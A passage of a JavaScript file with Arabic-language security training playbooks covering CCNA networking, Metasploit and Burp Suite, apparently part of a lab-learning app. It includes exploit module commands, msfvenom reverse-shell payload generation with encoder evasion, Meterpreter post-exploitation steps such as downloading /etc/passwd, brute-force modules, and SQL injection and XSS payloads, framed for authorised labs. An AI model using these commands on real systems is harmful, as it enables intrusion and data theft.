      ['راجع اللوجز أسبوعيًا', 'sudo grep "Failed password" /var/log/auth.log | wc -l', 'عدد محاولات التخمين عليك الأسبوع ده'],
      ['اختبر نفسك', '', 'شغّل هجوم من ماشين الهجمات على اللاب، وبعدين دور على أثره في اللوجز هنا. كده بتتعلم الهجوم والدفاع مع بعض.']
    ]}
  ];

  /* ---------- CCNA networking machine ---------- */
  var CCNA_PLAYBOOKS = [
    { title: '📘 نموذج OSI وTCP/IP', steps: [
      ['طبقات OSI السبعة', '', 'Physical (كابلات وإشارات) ← Data Link (MAC وSwitch) ← Network (IP وRouter) ← Transport (TCP/UDP وبورتات) ← Session ← Presentation ← Application (HTTP وDNS). احفظها: Please Do Not Throw Sausage Pizza Away.'],
      ['TCP مقابل UDP', '', 'TCP موثوق وبيأكد الاستلام ويرتب البيانات (ويب وإيميل). UDP سريع من غير تأكيد (فيديو وDNS وألعاب).'],
      ['المصافحة الثلاثية', '', 'TCP بيبدأ بـSYN ثم SYN-ACK ثم ACK. فهمها أساس كشف هجمات SYN Flood والفحص بـNmap.'],
      ['أشهر البورتات', '', 'FTP 21، SSH 22، Telnet 23، DNS 53، HTTP 80، HTTPS 443، SMB 445، RDP 3389. دي نفس البورتات اللي بتشوفها في فحص Nmap.']
    ]},
    { title: '🔢 عناوين IP وSubnetting', steps: [
      ['العنوان الخاص والعام', '', 'الخاص جوه شبكتك: 10.0.0.0/8 و172.16.0.0/12 و192.168.0.0/16. العام على النت وبيتوزع من مزود الخدمة.'],
      ['معنى /24', '', 'أول 24 بت للشبكة و8 للأجهزة: 256 عنوان، 254 جهاز صالح بعد حذف عنوان الشبكة والبرودكاست.'],
      ['مثال محلول: 192.168.1.0/26', '', 'الـ/26 يعني بلوك 64: الشبكات 0 و64 و128 و192. كل شبكة 62 جهاز. الشبكة الأولى: من 192.168.1.1 لحد 192.168.1.62 والبرودكاست .63.'],
      ['حساب عدد الأجهزة', '', 'عدد الأجهزة = 2 أس (32 ناقص البريفكس) ناقص 2. مثال /27: 2 أس 5 ناقص 2 = 30 جهاز.'],
      ['عنوان الشبكة والبرودكاست', '', 'أول عنوان في الشبكة هو عنوانها وما يتعينش لجهاز، وآخر عنوان برودكاست بيكلم كل الأجهزة.'],
      ['APIPA', '', 'لو جهاز خد 169.254.x.x يبقى ما وصلش لخادم DHCP. علامة تشخيص مهمة.']
    ]},
    { title: '🔀 السويتشينج وVLAN', steps: [
      ['السويتش بيشتغل إزاي', '', 'بيتعلم عناوين MAC من الترافيك وبيبني جدول، وبعدين يبعت الفريم للبورت الصح بس بدل ما يغرّق الكل.'],
      ['عرض جدول MAC', 'show mac address-table', 'على سويتش سيسكو'],
      ['إنشاء VLAN', 'vlan 10', 'وبعدين name Sales — من وضع الإعدادات العامة'],
      ['تعيين بورت لـVLAN', 'interface fastEthernet 0/1', 'وبعدين switchport mode access ثم switchport access vlan 10'],
      ['Trunk بين سويتشين', 'switchport mode trunk', 'بيشيل ترافيك كل الـVLANs وبيعلمها بـ802.1Q'],
      ['STP بيمنع اللوب', '', 'لو في مسارين بين سويتشين من غير STP، البرودكاست هيلف للأبد ويوقع الشبكة. STP بيقفل مسار احتياطي ويفتحه عند الحاجة.'],
      ['أمان البورت', 'switchport port-security', 'بيحدد عدد عناوين MAC المسموحة على البورت وبيقفل لو حد غريب وصل']
    ]},
    { title: '🛣️ الراوتنج', steps: [
      ['الراوتر بيقرر إزاي', '', 'بيبص على IP الوجهة ويدور في جدول الراوتنج على أطول تطابق (Longest Prefix Match) ويبعت للخطوة الجاية.'],
      ['عرض جدول الراوتنج', 'show ip route', 'C يعني متصل مباشرة، S ثابت، O يعني OSPF'],
      ['راوت ثابت', 'ip route 192.168.2.0 255.255.255.0 192.168.1.1', 'شبكة الوجهة ثم القناع ثم الخطوة الجاية'],
      ['Default Route', 'ip route 0.0.0.0 0.0.0.0 192.168.1.1', 'أي وجهة مش معروفة تروح للراوتر ده — ده باب النت'],
      ['OSPF باختصار', 'router ospf 1', 'وبعدين network 192.168.1.0 0.0.0.255 area 0 — بروتوكول بيحسب أقصر مسار وبيتحدث تلقائيًا'],
      ['مسافة إدارية', '', 'لما نفس الشبكة تيجي من مصدرين، الأقل مسافة إدارية يكسب: متصل 0، ثابت 1، OSPF 110.']
    ]},
    { title: '🌍 NAT وDHCP وDNS', steps: [
      ['NAT بيعمل إيه', '', 'بيترجم عناوين خاصة كتير لعنوان عام واحد عشان كل البيت يطلع نت من IP واحد. عشان كده عنوانك بره غير عنوانك جوه.'],
      ['DHCP بيوزع العناوين', '', 'الجهاز بيطلب بـDiscover، الخادم يعرض Offer، الجهاز يطلب Request، الخادم يؤكد ACK. احفظها DORA.'],
      ['حجز عنوان ثابت', '', 'لو سيرفر أو طابعة، احجز له عنوان في DHCP أو عيّنه ثابت بره نطاق التوزيع عشان ما يحصلش تعارض.'],
      ['DNS بيترجم الأسماء', 'nslookup example.com', 'من غير DNS هتكتب IPs بدل أسماء المواقع. هجمات تسميم DNS بتحولك لمواقع مزيفة.'],
      ['فحص إعدادات جهازك', 'ipconfig /all', 'على ويندوز: العنوان والقناع والبوابة وDNS في نظرة واحدة']
    ]},
    { title: '🧱 ACL وقوائم التحكم', steps: [
      ['ACL يعني إيه', '', 'قائمة قواعد على الراوتر بتسمح أو تمنع ترافيك حسب المصدر والوجهة والبورت. أول قاعدة تطابق بتتنفذ.'],
      ['منع شبكة من الوصول', 'access-list 10 deny 192.168.5.0 0.0.0.255', 'وبعدين access-list 10 permit any عشان الباقي يعدي'],
      ['تطبيق ACL على إنترفيس', 'interface gigabitEthernet 0/0', 'وبعدين ip access-group 10 in'],
      ['القاعدة الذهبية', '', 'في آخر كل ACL في منع ضمني لكل حاجة. لو نسيت permit any هتقفل الشبكة كلها.'],
      ['ACL موسعة', 'access-list 100 deny tcp any any eq 23', 'بتمنع Telnet من أي حد لأي حد — مثال عملي للأمان']
    ]},
    { title: '⌨️ أوامر سيسكو IOS', steps: [
      ['أوضاع الإعداد', '', 'User EXEC (>) ثم Privileged (#) بأمر enable، ثم Global Config بـconfigure terminal، ثم وضع الإنترفيس.'],
      ['حفظ الإعدادات', 'copy running-config startup-config', 'من غير الحفظ ده، أي إعادة تشغيل بتمسح شغلك'],
      ['عرض الإعدادات', 'show running-config', 'الإعدادات الشغالة دلوقت'],
      ['حالة الإنترفيسات', 'show ip interface brief', 'كل إنترفيس وعنوانه وحالته في جدول واحد'],
      ['تعيين IP لإنترفيس', 'ip address 192.168.1.1 255.255.255.0', 'وبعدين no shutdown عشان يشتغل'],
      ['تسمية الجهاز', 'hostname R1', 'من وضع الإعدادات العامة'],
      ['كلمة مرور للكونسول', 'line console 0', 'وبعدين password كلمة-سر ثم login'],
      ['SSH بدل Telnet', 'ip domain-name lab.local', 'وبعدين crypto key generate rsa — إدارة مشفرة بدل نص صريح']
    ]},
    { title: '📶 الوايرلس', steps: [
      ['قنوات الواي فاي', '', 'في 2.4GHz القنوات اللي ما بتتداخلش: 1 و6 و11. اختيار قناة زحمة بيبطأ الشبكة.'],
      ['WPA2 وWPA3', '', 'WPA3 الأحدث والأقوى. WEP مكسور من زمان وWPS ثغرة معروفة — اقفلهم.'],
      ['SSID مخفي مش أمان', '', 'إخفاء اسم الشبكة ما بيحميهاش، الأدوات بتشوفها عادي. الحماية الحقيقية كلمة مرور قوية وتشفير حديث.'],
      ['شبكة ضيوف', '', 'اعزل الضيوف عن شبكتك الأساسية بـVLAN أو SSID منفصل عشان ما يوصلوا لأجهزتك.']
    ]},
    { title: '🩺 تشخيص الأعطال', steps: [
      ['منهجية الطبقات', '', 'ابدأ من تحت: كابل وبورت شغالين؟ بعدين IP صح؟ بعدين البوابة؟ بعدين DNS؟ ما تقفزش لآخر طبقة.'],
      ['اختبر نفسك الأول', 'ping 127.0.0.1', 'لو ده فشل المشكلة في الجهاز نفسه'],
      ['اختبر البوابة', 'ping 192.168.1.1', 'لو البوابة ما ردتش المشكلة محلية: كابل أو سويتش أو إعداد IP'],
      ['اختبر النت برقم', 'ping 8.8.8.8', 'لو رد والمواقع ما فتحتش، المشكلة DNS مش اتصال'],
      ['تتبع المسار', 'tracert 8.8.8.8', 'بيوريك الترافيك بيقف فين بالظبط (traceroute في لينكس)'],
      ['جدول ARP', 'arp -a', 'مين على شبكتك المحلية وعناوين MAC بتاعتهم']
    ]},
    { title: '🔐 أمان الشبكة الأساسي', steps: [
      ['غيّر كلمات المرور الافتراضية', '', 'أول خطوة في أي جهاز شبكة. كلمات المصنع معروفة ومنشورة، وبيها اتعمل جيش Mirai.'],
      ['اقفل الخدمات الزيادة', '', 'كل بورت مفتوح باب محتمل. اقفل Telnet وHTTP للإدارة واستخدم SSH وHTTPS.'],
      ['تقسيم الشبكة', '', 'VLANs بتفصل الأقسام والسيرفرات عن المستخدمين، فاختراق قسم ما يوصلش للباقي.'],
      ['تحديث الفيرموير', '', 'ثغرات الراوترات والسويتشات بتتصلح بالتحديثات. جهاز قديم من غير تحديث هدف سهل.'],
      ['نسخ احتياطي للإعدادات', 'copy running-config tftp:', 'عشان لو الجهاز وقع ترجع إعداداته في دقايق']
    ]}
  ];

  /* ---------- Metasploit detailed machine ---------- */
  var MSF_PLAYBOOKS = [
    { title: '📘 الأساسيات', steps: [
      ['Metasploit بيعمل إيه', '', 'إطار عمل بيجمع الثغرات الجاهزة (exploits) والحمولات (payloads) وأدوات ما بعد الاختراق في مكان واحد، بدل ما تكتب كل هجوم من الصفر.'],
      ['تشغيل الكونسول', 'msfconsole', 'بيفتح واجهة Metasploit. أول مرة بياخد وقت على ما يحمل الموديولات.'],
      ['المساعدة', 'help', 'كل الأوامر الأساسية. وhelp وبعده اسم أمر بيشرح الأمر ده.'],
      ['تحديث Metasploit', 'sudo apt update && sudo apt install metasploit-framework', 'على كالي التحديث بيجيب exploits جديدة'],
      ['الخروج', 'exit', 'بيقفل الكونسول وينهي الجلسات المفتوحة'],
      ['القاعدة الذهبية', '', 'كل اللي هنا على ماشينز اللاب بتاعتك بس. الـIP في الأوامر هو ماشين اللاب.']
    ]},
    { title: '🔍 البحث واختيار الموديول', steps: [
      ['بحث عام', 'search vsftpd', 'بيدور في كل الموديولات بالكلمة دي'],
      ['بحث بنوع', 'search type:exploit platform:linux', 'فلترة بالنوع والمنصة مع بعض'],
      ['بحث برقم CVE', 'search cve:2017-0144', 'دي ثغرة EternalBlue المشهورة'],
      ['اختيار موديول', 'use exploit/unix/ftp/vsftpd_234_backdoor', 'بعد الاختيار البرومبت بيتغير لاسم الموديول'],
      ['معلومات الموديول', 'info', 'بيشرح الثغرة والأهداف المدعومة والمراجع. اقراه قبل ما تشغل أي حاجة.'],
      ['الرجوع لورا', 'back', 'بيخرج من الموديول الحالي من غير ما يقفل الكونسول']
    ]},
    { title: '⚙️ الإعدادات Options', steps: [
      ['عرض الإعدادات', 'show options', 'اللي عليها Required لازم تتملى قبل التشغيل'],
      ['هدف الهجوم', 'set RHOSTS {IP}', 'عنوان ماشين اللاب اللي هتهاجمها'],
      ['بورت الهدف', 'set RPORT 21', 'غالبًا بييجي جاهز صح من الموديول'],
      ['عنوانك انت', 'set LHOST 192.168.56.1', 'العنوان اللي الشل العكسي هيتصل بيه — غيّره لعنوان جهازك على شبكة اللاب'],
      ['بورت الاستماع', 'set LPORT 4444', 'البورت اللي هتستنى عليه الاتصال الراجع'],
      ['إعداد عام لكل الموديولات', 'setg RHOSTS {IP}', 'بيفضل ثابت حتى لو غيرت الموديول — يوفر إعادة كتابة'],
      ['مسح إعداد', 'unset RHOSTS', 'وبـunsetg للإعداد العام'],
      ['التحقق قبل الهجوم', 'check', 'بعض الموديولات تقدر تقولك الهدف مصاب ولا لأ من غير هجوم كامل']
    ]},
    { title: '📦 الـPayloads', steps: [
      ['Payload يعني إيه', '', 'الكود اللي بيتنفذ على الجهاز بعد نجاح الثغرة: شل عادي، أو Meterpreter، أو تنفيذ أمر واحد.'],
      ['عرض المتاح للموديول', 'show payloads', 'مش كل payload ينفع مع كل exploit'],
      ['اختيار Payload', 'set payload linux/x86/meterpreter/reverse_tcp', 'Meterpreter شل عكسي للينكس'],
      ['Reverse مقابل Bind', '', 'Reverse: الجهاز المصاب بيتصل بيك (بيعدي من جدران حماية أكتر). Bind: الجهاز بيفتح بورت وانت تتصل بيه.'],
      ['Staged مقابل Stageless', '', 'Staged بيبعت حتة صغيرة تجيب الباقي (meterpreter/reverse_tcp). Stageless كله في حتة واحدة (meterpreter_reverse_tcp).'],
      ['تشغيل الهجوم', 'run', 'أو exploit — نفس النتيجة. وrun -j بيشغله في الخلفية.']
    ]},
    { title: '🛠️ msfvenom', steps: [
      ['msfvenom بيعمل إيه', '', 'بيولّد ملفات payload جاهزة بصيغ مختلفة للتدريب في اللاب: ELF للينكس، EXE لويندوز، APK لأندرويد.'],
      ['قائمة الـpayloads', 'msfvenom -l payloads', 'كل اللي يقدر يولده'],
      ['توليد ELF للاب', 'msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f elf -o shell.elf', 'غيّر LHOST لعنوان جهازك'],
      ['مستمع استقبال', 'use exploit/multi/handler', 'وبعدين set payload نفس اللي ولدته وset LHOST وLPORT ثم run'],
      ['ترميز الـpayload', 'msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -e x86/shikata_ga_nai -f elf -o shell.elf', 'الترميز بيغير شكل الكود — للتعليم وفهم كشف الأنتي فايرس']
    ]},
    { title: '🎛️ الجلسات Sessions', steps: [
      ['عرض الجلسات', 'sessions', 'كل جلسة برقمها ونوعها والهدف'],
      ['دخول جلسة', 'sessions -i 1', 'رقم الجلسة اللي عايز تتفاعل معاها'],
      ['تعليق جلسة والرجوع', 'background', 'من جوه Meterpreter: بيرجعك للكونسول والجلسة تفضل عايشة'],
      ['قفل جلسة', 'sessions -k 1', 'بينهي الجلسة رقم 1'],
      ['ترقية شل عادي', 'sessions -u 1', 'بيحول الشل العادي لـMeterpreter لو أمكن']
    ]},
    { title: '🐚 أوامر Meterpreter', steps: [
      ['أنا مين وعلى إيه', 'sysinfo', 'وبعده getuid لمعرفة المستخدم الحالي'],
      ['تصفح الملفات', 'ls', 'وبعده cd للتنقل وpwd للمجلد الحالي'],
      ['تنزيل ملف', 'download /etc/passwd', 'بينزله على جهازك من ماشين اللاب'],
      ['رفع ملف', 'upload file.txt /tmp/', 'بيرفع ملف من جهازك لماشين اللاب'],
      ['شل نظام عادي', 'shell', 'بيفتح شل لينكس عادي جوه الجلسة، وexit للرجوع'],
      ['العمليات الشغالة', 'ps', 'كل العمليات وأرقامها — أساس الانتقال لعملية تانية'],
      ['الانتقال لعملية', 'migrate 1234', 'بينقل الجلسة لعملية برقمها عشان ما تموتش لو العملية الأصلية قفلت'],
      ['رفع الصلاحيات', 'getsystem', 'بيجرب طرق معروفة لرفع الصلاحيات على ويندوز اللاب'],
      ['لقطة شبكة', 'ipconfig', 'عناوين الشبكة على الجهاز المصاب — بداية التحرك الجانبي']
    ]},
    { title: '🧰 موديولات مساعدة Auxiliary', steps: [
      ['Auxiliary يعني إيه', '', 'موديولات مش هجوم مباشر: فحص، تخمين، جمع معلومات. نص شغل Metasploit الحقيقي منها.'],
      ['فحص بورتات', 'use auxiliary/scanner/portscan/tcp', 'وبعدين set RHOSTS {IP} ثم run'],
      ['فحص SMB', 'use auxiliary/scanner/smb/smb_version', 'بيعرف إصدار Samba على الهدف'],
      ['كشف EternalBlue', 'use auxiliary/scanner/smb/smb_ms17_010', 'بيقولك الهدف مصاب ولا لأ من غير هجوم'],
      ['تخمين SSH', 'use auxiliary/scanner/ssh/ssh_login', 'بيجرب يوزرز وكلمات مرور من ملفاتك على لابك'],
      ['فحص FTP مجهول', 'use auxiliary/scanner/ftp/anonymous', 'بيشوف لو FTP بيقبل دخول من غير كلمة مرور']
    ]},
    { title: '🎯 هجمات اللاب المشهورة', steps: [
      ['vsftpd Backdoor', 'use exploit/unix/ftp/vsftpd_234_backdoor', 'وبعدين set RHOSTS {IP} ثم run — شل root على طول'],
      ['Samba usermap', 'use exploit/multi/samba/usermap_script', 'ثغرة Samba 3.0.x على Metasploitable'],
      ['EternalBlue', 'use exploit/windows/smb/ms17_010_eternalblue', 'على ماشين ويندوز لاب مصابة بس'],
      ['DistCC', 'use exploit/unix/misc/distcc_exec', 'تنفيذ أوامر عن بعد على بورت 3632'],
      ['UnrealIRCd', 'use exploit/unix/irc/unreal_ircd_3281_backdoor', 'باب خلفي في سيرفر IRC قديم'],
      ['Tomcat Manager', 'use exploit/multi/http/tomcat_mgr_upload', 'لو بيانات المدير افتراضية أو ضعيفة']
    ]},
    { title: '🗄️ قاعدة البيانات والمساحات', steps: [
      ['حالة قاعدة البيانات', 'db_status', 'لازم تكون متصلة عشان تحفظ نتائج الفحص'],
      ['فحص وحفظ تلقائي', 'db_nmap -sV {IP}', 'بيفحص بـNmap ويحفظ النتيجة جوه Metasploit'],
      ['الأجهزة المحفوظة', 'hosts', 'كل الأجهزة اللي فحصتها قبل كده'],
      ['الخدمات المحفوظة', 'services', 'البورتات والخدمات المكتشفة'],
      ['مساحة عمل جديدة', 'workspace -a lab1', 'بيفصل شغل كل لاب عن التاني'],
      ['التبديل بين المساحات', 'workspace lab1', 'وبـworkspace بس بتشوف الكل']
    ]},
    { title: '🩺 مشاكل وحلولها', steps: [
      ['الهجوم فشل من غير رسالة', '', 'غالبًا LHOST غلط أو الهدف مش مصاب أصلًا. راجع info وshow options واتأكد من إصدار الخدمة بـNmap.'],
      ['جلسة فتحت وقفلت بسرعة', '', 'الـpayload مش مناسب لمعمارية الهدف أو الأنتي فايرس قتله. جرّب payload تاني أو stageless.'],
      ['No session was created', '', 'الثغرة ما نجحتش: إصدار مختلف، أو بورت مقفول، أو RHOSTS غلط. ابدأ بفحص Nmap من جديد.'],
      ['الكونسول بطيء', 'msfconsole -q', 'الوضع الهادي من غير بانر — أسرع في الفتح'],
      ['نسيت إعداداتك', 'show options', 'راجع كل قيمة قبل run، خصوصًا RHOSTS وLHOST']
    ]}
  ];

  /* ---------- Burp Suite machine ---------- */
  var BURP_PLAYBOOKS = [
    { title: '📘 إيه هو Burp Suite', steps: [
      ['Burp بيعمل إيه', '', 'بروكسي بيقف بين المتصفح والموقع: بيمسك كل طلب ورد، وبيخليك تشوفهم وتعدّلهم قبل ما يوصلوا. دي الأداة الأساسية في اختبار أمان الويب.'],
      ['ليه بتاع الويب بالذات', '', 'لأن أغلب ثغرات الويب بتظهر لما تعدّل الطلب بإيدك: تغيّر رقم، تضيف علامة، تشيل باراميتر. المتصفح العادي ما بيديكش التحكم ده.'],
      ['Community ولا Professional', '', 'المجاني Community كفاية للتعلم والشغل اليدوي كله تقريبًا. Professional بيضيف Scanner تلقائي كامل وIntruder سريع وCollaborator، وIntruder في المجاني بطيء عمدًا.'],
      ['القاعدة الذهبية', '', 'كل اللي هنا على لاباتك انت أو منصات تدريب مصرح بيها بس: DVWA وJuice Shop وPortSwigger Web Security Academy. أي موقع حقيقي من غير تصريح مكتوب = ممنوع.'],
      ['خريطة الأدوات', '', 'Proxy للمسك، Target لخريطة الموقع، Repeater لإعادة الإرسال، Intruder للأتمتة، Decoder لفك الترميز، Comparer للمقارنة. هنتعلمهم واحدة واحدة.']
    ]},
    { title: '⬇️ التثبيت والإعداد', steps: [
      ['نزّل Burp Community', 'portswigger.net/burp/communitydownload', 'نزّل النسخة المجانية لنظامك من موقع PortSwigger الرسمي. على كالي هو موجود أصلًا غالبًا.'],
      ['مشروع مؤقت ولا محفوظ', '', 'Temporary project بيتمسح لما تقفل، ومناسب للتجربة السريعة. المشروع المحفوظ على القرص بيخلي شغلك وتاريخك موجودين، استخدمه في أي شغل بجد.'],
      ['جولة في الواجهة', '', 'التبويبات فوق: Dashboard وTarget وProxy وIntruder وRepeater وSequencer وDecoder وComparer وExtensions وSettings. كل تبويب أداة لوحده.'],
      ['الإعدادات اللي تهمك أول مرة', 'Proxy > Proxy settings > 127.0.0.1:8080', 'اتأكد إن البروكسي شغال على 127.0.0.1 وبورت 8080. ده العنوان اللي المتصفح هيبعت عليه الترافيك.'],
      ['احفظ شغلك', 'Ctrl+S', 'احفظ المشروع كل شوية. لو Burp قفل فجأة وانت في مشروع مؤقت، كل التاريخ بيضيع.']
    ]},
    { title: '🌐 ربط المتصفح والشهادة', steps: [
      ['أسهل طريق: Burp Browser', 'Proxy > Open browser', 'متصفح جاهز مربوط بالبروكسي والشهادة متثبتة فيه. ابدأ بيه وانت بتتعلم، ووفّر على نفسك الإعداد اليدوي.'],
      ['Firefox يدويًا', 'Settings > Network Settings > Manual proxy: 127.0.0.1 : 8080', 'حط HTTP Proxy على 127.0.0.1 وبورت 8080، وعلّم على استخدام نفس البروكسي لـHTTPS.'],
      ['FoxyProxy يريّحك', '', 'إضافة FoxyProxy بتخليك تشغّل وتطفي البروكسي بضغطة، بدل ما تدخل الإعدادات كل مرة. اعمل بروفايل اسمه Burp على 127.0.0.1:8080.'],
      ['شهادة CA عشان HTTPS', 'http://burpsuite', 'افتح العنوان ده من المتصفح المربوط ونزّل شهادة CA، وبعدين استوردها في المتصفح كسلطة شهادات موثوقة. من غيرها كل موقع HTTPS هيطلع تحذير.'],
      ['اتأكد إن الربط شغال', '', 'افتح أي موقع من المتصفح المربوط، وبص في Proxy > HTTP history. لو الطلبات بتظهر هناك، الربط سليم.'],
      ['اقفل Intercept وانت بتتصفح عادي', 'Proxy > Intercept is off', 'لو Intercept شغال وانت مش واخد بالك، كل طلب هيقف يستناك والمتصفح هيبان مهنج. شغّله بس وانت قاصد تمسك طلب.']
    ]},
    { title: '📨 HTTP اللي لازم تفهمه', steps: [
      ['الطلب شكله إيه', 'GET /profile?id=5 HTTP/1.1', 'أول سطر: الطريقة والمسار والباراميترز. بعده هيدرز زي Host وCookie، وسطر فاضي، وبعدين الجسم لو في بيانات مبعوتة.'],
      ['GET وPOST', '', 'GET بيطلب بيانات والباراميترز باينة في العنوان. POST بيبعت بيانات في الجسم، زي تسجيل الدخول والنماذج. الاتنين بيتعدلوا في Burp عادي.'],
      ['الهيدرز المهمة', 'Host / Cookie / User-Agent / Referer / Authorization', 'Host بيقول الموقع، Cookie بيحمل جلستك، Authorization بيحمل توكن الدخول. تعديل أي واحد فيهم ممكن يغيّر رد السيرفر.'],
      ['الكوكيز والجلسة', 'Cookie: session=abc123', 'السيرفر بيعرفك من كوكي الجلسة. لو غيّرت قيمتها أو شلتها، ممكن تبقى مستخدم تاني أو تخرج بره الحساب. جرّب على اللاب بس.'],
      ['أكواد الرد', '200 OK / 301 Redirect / 403 Forbidden / 404 Not Found / 500 Error', '200 نجاح، 302 تحويل لصفحة تانية (غالبًا بعد تسجيل دخول)، 403 ممنوع، 404 مش موجود، 500 غلطة في السيرفر ودي علامة تستاهل التحقيق.'],
      ['الباراميترز هي الملعب', '?id=5&sort=asc', 'أي قيمة جاية من عندك، السيرفر المفروض ما يثقش فيها. شغلك في Burp إنك تغيّر القيم دي وتشوف السيرفر هيتصرف إزاي.']
    ]},
    { title: '🕸️ Proxy وIntercept', steps: [
      ['امسك طلب', 'Proxy > Intercept is on', 'شغّل Intercept واعمل أي حركة في المتصفح. الطلب هيقف قدامك قبل ما يوصل للسيرفر، وتقدر تقراه وتعدّله.'],
      ['Forward وDrop', '', 'Forward بيمرر الطلب بعد تعديلك، وDrop بيرميه ومبيوصلش أصلًا. جرّب ترمي طلب وتشوف الموقع هيعمل إيه من غيره.'],
      ['عدّل وانت واقف', '', 'غيّر قيمة باراميتر في الطلب الممسوك وبعدين Forward. دي أسرع طريقة تحس بيها إنك متحكم في الترافيك فعلًا.'],
      ['HTTP History', 'Proxy > HTTP history', 'كل طلب عدى على البروكسي متسجل هنا حتى لو Intercept مقفول. من هنا بتبعت أي طلب لـRepeater أو Intruder بكليك يمين.'],
      ['Scope وفلترة الترافيك', 'Target > Scope > Add', 'حدّد نطاق اللاب بس، وبعدين فلتر التاريخ على In-scope items only. كده الزحمة بتاعة المواقع التانية بتختفي وتركيزك بيبقى على الهدف.'],
      ['قواعد Intercept الذكية', '', 'من إعدادات البروكسي تقدر تخلي Intercept يمسك بس طلبات النطاق بتاعك أو الطرق اللي تهمك، بدل ما يقف على كل صورة وملف.']
    ]},
    { title: '🎯 Target وSite Map', steps: [
      ['خريطة الموقع بتتبني لوحدها', 'Target > Site map', 'كل ما تتصفح اللاب من المتصفح المربوط، Burp بيرسم شجرة الصفحات والملفات اللي شافها. اتصفح الموقع كله الأول قبل أي هجوم.'],
      ['اكتشف الصفحات المخفية', '', 'بص على المسارات اللي ظهرت في الخريطة ومش باينة في القوائم، زي صفحات إدارة أو ملفات قديمة. دي غالبًا أضعف حتة.'],
      ['الباراميترز في الخريطة', '', 'كل طلب في الخريطة بيوريك باراميترزاته. اعمل قائمة بالباراميترز اللي بتاخد أرقام أو نصوص، دي اللي هتجرب عليها بعدين.'],
      ['Issue definitions في Professional', '', 'في النسخة المدفوعة الـScanner بيعلّم على الثغرات في الخريطة. في المجاني انت اللي بتدور بعينك، وده بيعلمك أكتر أصلًا.']
    ]},
    { title: '🔁 Repeater قلب الشغل', steps: [
      ['ابعت طلب لـRepeater', 'Ctrl+R', 'من أي طلب في التاريخ، كليك يمين Send to Repeater أو اختصار Ctrl+R. كده عندك نسخة تقدر تعدّل وتبعت منها براحتك.'],
      ['عدّل وابعت وشوف الرد', 'Ctrl+Space', 'غيّر قيمة واحدة بس كل مرة وابعت، وقارن الرد. تغيير واحد في المرة هو اللي بيخليك تعرف إيه اللي عمل الفرق.'],
      ['سمّي التبويبات', '', 'كليك يمين على تبويب Repeater وسمّيه باسم التجربة، زي login-bypass أو idor-test. بعد ساعة شغل هتشكر نفسك.'],
      ['بص على الرد بذكاء', '', 'قارن طول الرد وكوده والمحتوى بين المحاولات. رد أطول أو كود مختلف أو رسالة جديدة = علامة إن تعديلك عمل حاجة.'],
      ['Render وPretty', '', 'تبويب Render بيوريك الرد كصفحة، وPretty بيرتب الكود. استخدمهم لما الرد يكون HTML أو JSON طويل ومش مقروء.']
    ]},
    { title: '💣 Intruder والأتمتة', steps: [
      ['Intruder بيعمل إيه', 'Ctrl+I', 'بياخد طلب ويبدّل قيم معلمة بعلامات § من قائمة كلمات، ويبعت نسخ كتير تلقائيًا. من التاريخ ابعت الطلب بـCtrl+I.'],
      ['Sniper قناص', '', 'مكان واحد بيتبدل بقيم القائمة واحدة ورا التانية. مناسب لتخمين باراميتر واحد زي رقم منتج أو كلمة مرور ليوزر معروف، على اللاب بس.'],
      ['Battering Ram', '', 'نفس القيمة بتتحط في كل الأماكن المعلمة في نفس الطلب. ينفع لما اليوزر والباسورد ممكن يكونوا نفس الكلمة في اللاب.'],
      ['Pitchfork', '', 'قائمتين ماشيين مع بعض سطر بسطر: يوزر من الأولى وباسورد من التانية بنفس الترتيب. مناسب لقوائم أزواج جاهزة.'],
      ['Cluster Bomb', '', 'كل تركيبات القوائم مع بعض: كل يوزر مع كل باسورد. أقوى واحد وعدد الطلبات بيكبر بسرعة، فاحسبها قبل ما تبدأ.'],
      ['اقرأ النتائج صح', '', 'رتّب النتائج حسب طول الرد أو الكود. الصف اللي شكله مختلف عن الباقيين هو غالبًا اللي نجح، افتحه وقارنه.'],
      ['بطء المجاني', '', 'Intruder في Community بطيء عمدًا، فخلي قوائمك صغيرة ومركزة وانت بتتعلم. المهارة في اختيار القائمة مش في حجمها.']
    ]},
    { title: '🧩 Decoder وComparer وSequencer', steps: [
      ['Decoder يفك الترميز', 'Ctrl+Shift+D', 'الصق أي نص مرمز واختار الفك: Base64 أو URL أو Hex أو HTML. لو شفت قيمة شبه aGVsbG8= في كوكي، دي غالبًا Base64.'],
      ['الترميز رايح جاي', '', 'بعد ما تفك وتعدّل، رمّز تاني بنفس الطريقة وحط القيمة في الطلب من Repeater. كده بتعدّل بيانات السيرفر فاكرها مقفولة.'],
      ['Comparer يقارن ردين', '', 'ابعت ردين لـComparer وهيعلّم على الفروق حرف حرف. ممتاز لما رد النجاح والفشل شبه بعض ومش شايف الفرق بعينك.'],
      ['Sequencer يفحص التوكنز', '', 'بيجمع عينات كتير من توكن جلسة أو إعادة تعيين كلمة مرور ويحكم على عشوائيتها. توكن متوقع = حسابات تتسرق.']
    ]},
    { title: '⚔️ هجمات ويب على اللاب', steps: [
      ['جهّز لابك الآمن', 'DVWA / OWASP Juice Shop / PortSwigger Academy', 'كل اللي جاي يتعمل على اللابات دي بس. DVWA وJuice Shop بيشتغلوا عندك محليًا، وAcademy لابات جاهزة من PortSwigger نفسها.'],
      ['SQL Injection الفكرة', '\' OR \'1\'=\'1', 'لو السيرفر بيبني استعلام قاعدة بيانات بنص من عندك، علامة الاقتباس ممكن تكسّر الاستعلام وتغيّر معناه. جرّبها في حقل دخول اللاب من Repeater.'],
      ['SQL Injection علامة النجاح والدفاع', '', 'النجاح: دخول من غير بيانات صح أو بيانات زيادة ظهرت أو رسالة خطأ قاعدة بيانات. الدفاع: Prepared Statements وعدم دمج نص المستخدم في الاستعلام أبدًا.'],
      ['XSS الفكرة', '<script>alert(1)</script>', 'لو الموقع بيعرض نصك في الصفحة من غير تنقية، ممكن تزرع كود جافاسكريبت يتنفذ في متصفح غيرك. جرّبها في حقل بحث أو تعليق اللاب.'],
      ['XSS علامة النجاح والدفاع', '', 'النجاح: نافذة alert تظهر أو الكود يتنفذ. الدفاع: ترميز المخرجات حسب السياق وتنقية HTML وسياسة CSP.'],
